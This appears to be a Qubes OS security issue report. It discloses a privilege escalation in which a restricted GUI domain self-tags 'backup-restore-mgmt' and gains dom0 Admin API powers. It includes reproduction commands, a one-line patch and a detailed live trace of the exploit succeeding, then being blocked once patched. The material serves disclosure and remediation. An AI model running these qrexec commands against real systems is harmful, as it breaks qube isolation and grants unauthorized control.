### Qubes OS release

Qubes OS 4.3.2 (R4.3, `qubes-core-dom0-4.3.53-1.fc41`); also affects `release4.3` (`d092db8b`) and `main` (`e4f81ba1`).

### Brief summary

An attacker who compromises a restricted GUI domain (`sys-gui`, `sys-gui-gpu`, or `sys-gui-vnc` deployed with the shipped `qvm.sys-gui` Salt formula in default or `admin-global-permissions: ro` mode) or any non-dom0 qube granted `include/admin-local-rwx` (allowing `admin.vm.tag.Set` on itself) can add the `backup-restore-mgmt` tag to itself and cross the `dom0` Admin API policy boundary. Because `/etc/qubes/policy.d/85-admin-backup-restore.policy` is shipped active by default (paranoid backup restore does not need to be in use), self-tagging `backup-restore-mgmt` immediately grants global VM creation (`admin.vm.Create.*`), enumeration of all out-of-scope qubes (`admin.vm.List`), and write access to any out-of-scope qube tagged `backup-restore-in-progress`. On bare-metal Qubes OS 4.3.2, a restricted `ro` GUI domain self-tagged `backup-restore-mgmt`, expanded `admin.vm.List` from 3 to 14 qubes, created a global `AppVM` on `dom0`, and changed an out-of-scope restoring qube's label. Protecting `backup-restore-*` in `dom0` also prevents a compromised paranoid-restore DisposableVM from adding `backup-restore-mgmt` to a restored qube (dom0-side root cause of #11358).

### Steps to reproduce

1. Configure a GUI domain using the shipped `qvm.sys-gui` Salt policy (`template-gui.jinja`) with `admin-global-permissions: ro` (which appends the GUI domain to `include/admin-local-rwx` on itself and its managed qubes).
2. Confirm from inside the GUI domain that `admin.vm.List` on `dom0` shows only in-scope qubes and `admin.vm.Create.AppVM` is refused.
3. Run `qrexec-client-vm <gui-domain> admin.vm.tag.Set+backup-restore-mgmt </dev/null` from inside the GUI domain, then retry `admin.vm.List` and `admin.vm.Create.AppVM` on `dom0`.

### Expected behavior

`AdminExtension.on_tag_set_or_remove()` denies non-dom0 `Set` and `Remove` calls for `backup-restore-*` tags, just as it already protects `created-by-`, `guivm-`, `audiovm-`, and `relayvm-`.

### Actual behavior

`admin.vm.tag.Set+backup-restore-mgmt` succeeds (`0\x00`), giving the restricted GUI domain all permissions in `85-admin-backup-restore.policy`:

```text
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-gui admin.vm.tag.Set+backup-restore-mgmt (payload='')
rc=0 stdout=b'0\x00' stderr=b''
rc=0 count=14 out_rip_present=True priv_dvm_present=True in_present=True ...
e2e-u23v-esc-vm CREATED (tags: audiovm-dom0 created-by-e2e-u23v-gui guivm-dom0 )
e2e-u23v-out-rip label after:  blue
```

### Additional information

PR: QubesOS/qubes-core-admin#<NEW_PR_NUM> (carries the full three-arm bare-metal traces and unit tests).

Related to QubesOS/qubes-issues#11358 (which tracks client-side tag cleanup in `qubes-core-admin-client#543`).

Raw proof and logs: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/6ab79dfb2890ad10aeaa0087ee42a95fc0d8f9b1/proofs/QubesOS__qubes-core-admin__protect-backup-restore-tags/README.md

<details><summary>Observed bare-metal Qubes OS 4.3.2 reproduction trace (Arm 1 stock, Arm 2 patched + 5 regressions, Arm 3 reverted)</summary>

```text
=== protect-backup-restore-tags COMPLETE 3-ARM LIVE PROOF (BARE-METAL dom0-bm) START 2026-12-14T06:48:25Z ===
HOST=dom0 BOOT_ID=2b9452b8-8c8e-474c-81a2-e988c10e27da KSM=0
Qubes release 4.3.2 (R4.3)
Linux dom0 6.18.64-1.qubes.fc41.x86_64 #1 SMP PREEMPT_DYNAMIC Tue Nov 24 07:25:54 UTC 2026 x86_64 GNU/Linux
total_memory           : 32658
free_memory            : 15501
xen_major              : 4
xen_minor              : 19
xen_extra              : .6
qubes-core-dom0-4.3.53-1.fc41.noarch
qubes-core-admin-client-4.3.36-1.fc41.noarch
qubes-core-qrexec-dom0-4.3.15-1.fc41.x86_64
xen-hypervisor-4.19.6-7.fc41.x86_64
stock admin.py: c5ddf2ec5cd47f2cc7fe29cea0959e55ade515279d6a22af35899ae069c6d2e6  /usr/lib/python3.13/site-packages/qubes/ext/admin.py
--- /root/e2e/verify-run/f04/backup/admin.py.stock	2026-10-17 00:00:00.000000000 +0000
+++ /root/e2e/verify-run/f04/admin.py.patched	2026-12-14 06:48:25.393792336 +0000
@@ -77,7 +77,7 @@
     def on_tag_set_or_remove(self, vm, event, arg, **kwargs):
         """Forbid changing specific tags"""
         # pylint: disable=unused-argument
-        if arg.startswith("created-by-") and not isinstance(
+        if arg.startswith(("created-by-", "backup-restore-")) and not isinstance(
             vm, qubes.vm.adminvm.AdminVM
         ):
             raise qubes.exc.PermissionDenied(
35b6868fb1aa71ccbd1b01a25394018c34d0bf4f1ca3758fcd39660d37624def  /root/e2e/verify-run/f04/admin.py.patched
==================== ARM 1: STOCK qubes/ext/admin.py (4.3.53) ====================
admin.py sha256: c5ddf2ec5cd47f2cc7fe29cea0959e55ade515279d6a22af35899ae069c6d2e6  /usr/lib/python3.13/site-packages/qubes/ext/admin.py
--- Pre-escalation baseline ---
rc=0 count=3 out_rip_present=False priv_dvm_present=False in_present=True vms=['dom0', 'e2e-u23v-gui', 'e2e-u23v-in']
$ e2e-u23v-gui -> qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce (payload='name=e2e-u23v-esc-pre label=red')
rc=126 stdout=b'' stderr=b'Request refused\n'
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-out-rip admin.vm.property.Set+label (payload='blue')
rc=126 stdout=b'' stderr=b'Request refused\n'
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-gui admin.vm.tag.Set+created-by-dom0 (payload='')
rc=0 stdout=b'' stderr=b''
--- Vector A: self-tag backup-restore-mgmt & escalate ---
tags before: audiovm-dom0 created-by-dom0 guivm-dom0 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-gui admin.vm.tag.Set+backup-restore-mgmt (payload='')
rc=0 stdout=b'0\x00' stderr=b''
tags after:  audiovm-dom0 backup-restore-mgmt created-by-dom0 guivm-dom0 
rc=0 count=14 out_rip_present=True priv_dvm_present=True in_present=True vms=['dom0', 'debian-13-xfce', 'default-dvm', 'disp2915', 'disp5237', 'other-dvm', 'e2e-u23v-gui', 'e2e-u23v-in', 'e2e-u23v-mgmt-dvm', 'e2e-u23v-mgmt-tpl', 'e2e-u23v-out-rip', 'e2e-u23v-priv-dvm', 'e2e-u23v-store', 'fedora-44-xfce']
$ e2e-u23v-gui -> qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce (payload='name=e2e-u23v-esc-vm label=red')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-esc-vm CREATED (tags: audiovm-dom0 created-by-e2e-u23v-gui guivm-dom0 )
e2e-u23v-out-rip label before: gray
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-out-rip admin.vm.property.Set+label (payload='blue')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-out-rip label after:  blue
--- Vector B (#11358 dom0-side): backup-restore-mgmt caller tags restoring qube backup-restore-mgmt ---
e2e-u23v-out-rip tags before: audiovm-dom0 backup-restore-in-progress created-by-dom0 guivm-dom0 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-out-rip admin.vm.tag.Set+backup-restore-mgmt (payload='')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-out-rip tags after:  audiovm-dom0 backup-restore-in-progress backup-restore-mgmt created-by-dom0 guivm-dom0 
--- Vector C: remove backup-restore-in-progress from in-scope restoring qube ---
e2e-u23v-in tags before: audiovm-dom0 backup-restore-in-progress created-by-dom0 guivm-e2e-u23v-gui 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-in admin.vm.tag.Remove+backup-restore-in-progress (payload='')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-in tags after:  audiovm-dom0 created-by-dom0 guivm-e2e-u23v-gui 
--- Vector D: set backup-restore-storage on in-scope qube ---
e2e-u23v-in tags before: audiovm-dom0 created-by-dom0 guivm-e2e-u23v-gui 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-in admin.vm.tag.Set+backup-restore-storage (payload='')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-in tags after:  audiovm-dom0 backup-restore-storage created-by-dom0 guivm-e2e-u23v-gui 
=== INSTALLING PATCHED qubes/ext/admin.py ===
==================== ARM 2: PATCHED qubes/ext/admin.py ====================
admin.py sha256: 35b6868fb1aa71ccbd1b01a25394018c34d0bf4f1ca3758fcd39660d37624def  /usr/lib/python3.13/site-packages/qubes/ext/admin.py
--- Pre-escalation baseline ---
rc=0 count=3 out_rip_present=False priv_dvm_present=False in_present=True vms=['dom0', 'e2e-u23v-gui', 'e2e-u23v-in']
$ e2e-u23v-gui -> qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce (payload='name=e2e-u23v-esc-pre label=red')
rc=126 stdout=b'' stderr=b'Request refused\n'
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-out-rip admin.vm.property.Set+label (payload='blue')
rc=126 stdout=b'' stderr=b'Request refused\n'
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-gui admin.vm.tag.Set+created-by-dom0 (payload='')
rc=0 stdout=b'' stderr=b''
--- Vector A: self-tag backup-restore-mgmt & escalate ---
tags before: audiovm-dom0 created-by-dom0 guivm-dom0 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-gui admin.vm.tag.Set+backup-restore-mgmt (payload='')
rc=0 stdout=b'' stderr=b''
tags after:  audiovm-dom0 created-by-dom0 guivm-dom0 
rc=0 count=3 out_rip_present=False priv_dvm_present=False in_present=True vms=['dom0', 'e2e-u23v-gui', 'e2e-u23v-in']
$ e2e-u23v-gui -> qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce (payload='name=e2e-u23v-esc-vm label=red')
rc=126 stdout=b'' stderr=b'Request refused\n'
e2e-u23v-esc-vm NOT created
e2e-u23v-out-rip label before: gray
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-out-rip admin.vm.property.Set+label (payload='blue')
rc=126 stdout=b'' stderr=b'Request refused\n'
e2e-u23v-out-rip label after:  gray
--- Vector B (#11358 dom0-side): backup-restore-mgmt caller tags restoring qube backup-restore-mgmt ---
e2e-u23v-out-rip tags before: audiovm-dom0 backup-restore-in-progress created-by-dom0 guivm-dom0 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-out-rip admin.vm.tag.Set+backup-restore-mgmt (payload='')
rc=0 stdout=b'' stderr=b''
e2e-u23v-out-rip tags after:  audiovm-dom0 backup-restore-in-progress created-by-dom0 guivm-dom0 
--- Vector C: remove backup-restore-in-progress from in-scope restoring qube ---
e2e-u23v-in tags before: audiovm-dom0 backup-restore-in-progress created-by-dom0 guivm-e2e-u23v-gui 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-in admin.vm.tag.Remove+backup-restore-in-progress (payload='')
rc=0 stdout=b'' stderr=b''
e2e-u23v-in tags after:  audiovm-dom0 backup-restore-in-progress created-by-dom0 guivm-e2e-u23v-gui 
--- Vector D: set backup-restore-storage on in-scope qube ---
e2e-u23v-in tags before: audiovm-dom0 created-by-dom0 guivm-e2e-u23v-gui 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-in admin.vm.tag.Set+backup-restore-storage (payload='')
rc=0 stdout=b'' stderr=b''
e2e-u23v-in tags after:  audiovm-dom0 created-by-dom0 guivm-e2e-u23v-gui 
=== ARM 2 MUST-KEEP-WORKING REGRESSION LIST (5 ITEMS) ===
[R1] e2e-u23v-gui sets its own keyboard-layout feature:
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-gui admin.vm.feature.Set+keyboard-layout (payload='us')
rc=0 stdout=b'0\x00' stderr=b''
  keyboard-layout=us
[R2] e2e-u23v-gui lists in-scope qubes (out-of-scope absent):
rc=0 count=3 out_rip_present=False priv_dvm_present=False in_present=True vms=['dom0', 'e2e-u23v-gui', 'e2e-u23v-in']
[R3] e2e-u23v-gui adds and removes a normal tag on in-scope e2e-u23v-in:
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-in admin.vm.tag.Set+e2e-u23v-probe-tag (payload='')
rc=0 stdout=b'0\x00' stderr=b''
  tags after add: audiovm-dom0 created-by-dom0 e2e-u23v-probe-tag guivm-e2e-u23v-gui 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-in admin.vm.tag.Remove+e2e-u23v-probe-tag (payload='')
rc=0 stdout=b'0\x00' stderr=b''
  tags after del: audiovm-dom0 created-by-dom0 guivm-e2e-u23v-gui 
[R4] dom0 adds and removes backup-restore-mgmt, backup-restore-in-progress, backup-restore-storage:
  dom0 add backup-restore-mgmt: OK
  dom0 del backup-restore-mgmt: OK
  dom0 add backup-restore-in-progress: OK
  dom0 del backup-restore-in-progress: OK
  dom0 add backup-restore-storage: OK
  dom0 del backup-restore-storage: OK
[R5] Live paranoid backup restore (--paranoid-mode --auto-close) still works with patched admin.py:
app: Starting restore process in a DisposableVM...
app: When operation completes, close its window manually.
qubesadmin.backup.dispvm: Restored domain e2e-u23v-src-bk was not tagged with restored-from-backup-* tag
app: Checking backup content...
app: The above VMs will be copied and added to your system.
app: Existing VMs will NOT be removed.
qubesadmin.backup: -> Restoring e2e-u23v-src-bk...
qubesadmin.backup: Extracting data: 68.4 MiB to restore
The following VMs are included in the backup:

-----------------+-------+----------------+-------+-------+
            name |  type |       template | netvm | label |
-----------------+-------+----------------+-------+-------+
 e2e-u23v-src-bk | AppVM | fedora-44-xfce |     - |   red |

qubesadmin.backup: -> Done.
qubesadmin.backup: -> Please install updates for all the restored templates.
exit code: 0
  R5_PARANOID_RESTORE_RC=0
  restored e2e-u23v-src-bk tags: audiovm-dom0 created-by-disp-backup-restore guivm-dom0 restored-from-backup-at-2026-12-14 
=== REVERTING TO STOCK qubes/ext/admin.py ===
==================== ARM 3: REVERTED STOCK qubes/ext/admin.py ====================
admin.py sha256: c5ddf2ec5cd47f2cc7fe29cea0959e55ade515279d6a22af35899ae069c6d2e6  /usr/lib/python3.13/site-packages/qubes/ext/admin.py
--- Pre-escalation baseline ---
rc=0 count=3 out_rip_present=False priv_dvm_present=False in_present=True vms=['dom0', 'e2e-u23v-gui', 'e2e-u23v-in']
$ e2e-u23v-gui -> qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce (payload='name=e2e-u23v-esc-pre label=red')
rc=126 stdout=b'' stderr=b'Request refused\n'
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-out-rip admin.vm.property.Set+label (payload='blue')
rc=126 stdout=b'' stderr=b'Request refused\n'
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-gui admin.vm.tag.Set+created-by-dom0 (payload='')
rc=0 stdout=b'' stderr=b''
--- Vector A: self-tag backup-restore-mgmt & escalate ---
tags before: audiovm-dom0 created-by-dom0 guivm-dom0 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-gui admin.vm.tag.Set+backup-restore-mgmt (payload='')
rc=0 stdout=b'0\x00' stderr=b''
tags after:  audiovm-dom0 backup-restore-mgmt created-by-dom0 guivm-dom0 
rc=0 count=14 out_rip_present=True priv_dvm_present=True in_present=True vms=['dom0', 'debian-13-xfce', 'default-dvm', 'disp2915', 'disp5237', 'other-dvm', 'e2e-u23v-gui', 'e2e-u23v-in', 'e2e-u23v-mgmt-dvm', 'e2e-u23v-mgmt-tpl', 'e2e-u23v-out-rip', 'e2e-u23v-priv-dvm', 'e2e-u23v-store', 'fedora-44-xfce']
$ e2e-u23v-gui -> qrexec-client-vm dom0 admin.vm.Create.AppVM+fedora-44-xfce (payload='name=e2e-u23v-esc-vm label=red')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-esc-vm CREATED (tags: audiovm-dom0 created-by-e2e-u23v-gui guivm-dom0 )
e2e-u23v-out-rip label before: gray
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-out-rip admin.vm.property.Set+label (payload='blue')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-out-rip label after:  blue
--- Vector B (#11358 dom0-side): backup-restore-mgmt caller tags restoring qube backup-restore-mgmt ---
e2e-u23v-out-rip tags before: audiovm-dom0 backup-restore-in-progress created-by-dom0 guivm-dom0 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-out-rip admin.vm.tag.Set+backup-restore-mgmt (payload='')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-out-rip tags after:  audiovm-dom0 backup-restore-in-progress backup-restore-mgmt created-by-dom0 guivm-dom0 
--- Vector C: remove backup-restore-in-progress from in-scope restoring qube ---
e2e-u23v-in tags before: audiovm-dom0 backup-restore-in-progress created-by-dom0 guivm-e2e-u23v-gui 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-in admin.vm.tag.Remove+backup-restore-in-progress (payload='')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-in tags after:  audiovm-dom0 created-by-dom0 guivm-e2e-u23v-gui 
--- Vector D: set backup-restore-storage on in-scope qube ---
e2e-u23v-in tags before: audiovm-dom0 created-by-dom0 guivm-e2e-u23v-gui 
$ e2e-u23v-gui -> qrexec-client-vm e2e-u23v-in admin.vm.tag.Set+backup-restore-storage (payload='')
rc=0 stdout=b'0\x00' stderr=b''
e2e-u23v-in tags after:  audiovm-dom0 backup-restore-storage created-by-dom0 guivm-e2e-u23v-gui 
=== protect-backup-restore-tags COMPLETE 3-ARM LIVE PROOF END 2026-12-14T06:49:45Z ===
FINAL rpm -V qubes-core-dom0: [missing     /usr/lib/python3.13/site-packages/qubes/ext/__pycache__/backup_restore.cpython-313.opt-1.pyc
..5....T.    /usr/lib/python3.13/site-packages/qubes/ext/__pycache__/backup_restore.cpython-313.pyc
.M.......    /var/run/qubes]
```

</details>

Written with AI assistance.
